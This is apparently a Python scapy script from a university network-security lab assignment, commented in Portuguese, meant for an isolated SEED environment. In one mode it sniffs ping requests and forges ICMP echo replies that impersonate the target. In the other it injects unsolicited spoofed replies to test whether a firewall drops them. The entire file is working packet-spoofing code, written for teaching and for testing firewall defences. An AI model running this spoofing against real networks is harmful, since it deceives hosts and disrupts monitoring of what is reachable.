#!/usr/bin/env python3
"""Sniffing and-then Spoofing (TP1, tasks 1.4 e 2.3) — cenario sniff_and_spoof.

Corre no atacante (tp4-atacante). Escuta pedidos ICMP echo (ping) e forja
respostas, de modo que o alvo recebe uma resposta "viva" mesmo de hosts que nao
existem ou que nunca responderam.

Dois modos, porque a posicao da firewall muda o que ela consegue defender:

  --modo lan (por omissao)
      Faz sniff dos echo request na LAN dos clientes e responde a impersonar o
      destino, de volta ao cliente que pediu. Como cliente e atacante estao na
      mesma LAN, a resposta forjada NAO atravessa a firewall (encaminhamento L3):
      o ataque funciona e a firewall nao o ve. Demonstra o limite de um firewall
      L3 contra spoofing intra-LAN (mitigacao e L2: ARP estatico, port security).

  --modo firewall
      Injeta respostas ICMP forjadas ATRAVES da firewall, destinadas ao servidor
      (type 0 sem pedido previo). A firewall deteta a resposta sem pedido
      autorizado e descarta-a, com o rotulo sniff_and_spoof. Demonstra a defesa
      de fronteira: a firewall recusa respostas anomalas que tentam entrar na
      zona protegida.

Uso (dentro do atacante):
    python3 /ataques/sniff_and_spoof/sniff_and_spoof.py --modo lan   [--iface eth0]
    python3 /ataques/sniff_and_spoof/sniff_and_spoof.py --modo firewall \\
        --servidor 10.44.30.10 --origem 10.44.10.10 [--n 10]

Lab isolado SEED apenas. NET_ADMIN/root necessario.
"""

import argparse
import datetime
import os
import time

from scapy.all import ICMP, IP, Raw, conf, send, sniff

# Em alguns kernels (ex. SEED aarch64) o socket de envio por omissao do scapy
# tenta pôr a interface em modo promiscuo e falha com "Protocol not available".
# Enviar por socket IP em bruto (L3RawSocket) evita esse caminho; o IP_HDRINCL
# mantem a origem forjada. Desligar tambem o promiscuo na escuta.
try:
    from scapy.all import L3RawSocket
    conf.L3socket = L3RawSocket
except Exception:
    pass
conf.sniff_promisc = 0


def agora():
    return datetime.datetime.now().strftime("%Y-%m-%dT%H:%M:%S")


def registo():
    pasta = os.path.join(os.path.dirname(os.path.abspath(__file__)), "saida")
    os.makedirs(pasta, exist_ok=True)
    return open(os.path.join(pasta, f"spoof-{agora().replace(':', '')}.log"),
                "a", encoding="utf-8", buffering=1)


def modo_lan(args, log):
    def linha(t):
        print(t, flush=True)
        log.write(t + "\n")

    linha(f"[{agora()}] modo LAN: a escutar echo request em {args.iface} e a forjar respostas")

    def ao_pacote(pkt):
        if ICMP not in pkt or pkt[ICMP].type != 8:  # 8 = echo request
            return
        alvo, pedinte = pkt[IP].dst, pkt[IP].src
        resposta = (IP(src=alvo, dst=pedinte) /
                    ICMP(type=0, id=pkt[ICMP].id, seq=pkt[ICMP].seq) /
                    (pkt[Raw].load if Raw in pkt else b""))
        send(resposta, verbose=0)
        linha(f"[{agora()}] pedido {pedinte} -> {alvo}; resposta FORJADA {alvo} -> {pedinte} "
              f"(id={pkt[ICMP].id}, seq={pkt[ICMP].seq})")

    sniff(iface=args.iface, filter="icmp", prn=ao_pacote, store=False)


def modo_firewall(args, log):
    def linha(t):
        print(t, flush=True)
        log.write(t + "\n")

    linha(f"[{agora()}] modo FIREWALL: a injetar {args.n} respostas ICMP forjadas "
          f"{args.origem} -> {args.servidor} (sem pedido previo)")
    for i in range(args.n):
        pkt = (IP(src=args.origem, dst=args.servidor) /
               ICMP(type=0, id=0x4242, seq=i) /
               Raw(load=b"sniff-and-spoof"))
        send(pkt, verbose=0)
        linha(f"[{agora()}] enviada resposta forjada #{i} para {args.servidor} "
              f"(a firewall deve descartar com rotulo sniff_and_spoof)")
        time.sleep(0.3)


def main():
    p = argparse.ArgumentParser()
    p.add_argument("--modo", choices=("lan", "firewall"), default="lan")
    p.add_argument("--iface", default="eth0")
    p.add_argument("--servidor", default="10.44.30.10")
    p.add_argument("--origem", default="10.44.10.10")
    p.add_argument("--n", type=int, default=10)
    args = p.parse_args()

    log = registo()
    try:
        (modo_firewall if args.modo == "firewall" else modo_lan)(args, log)
    except KeyboardInterrupt:
        pass
    finally:
        print(f"[{agora()}] terminado.", flush=True)
        log.close()


if __name__ == "__main__":
    main()
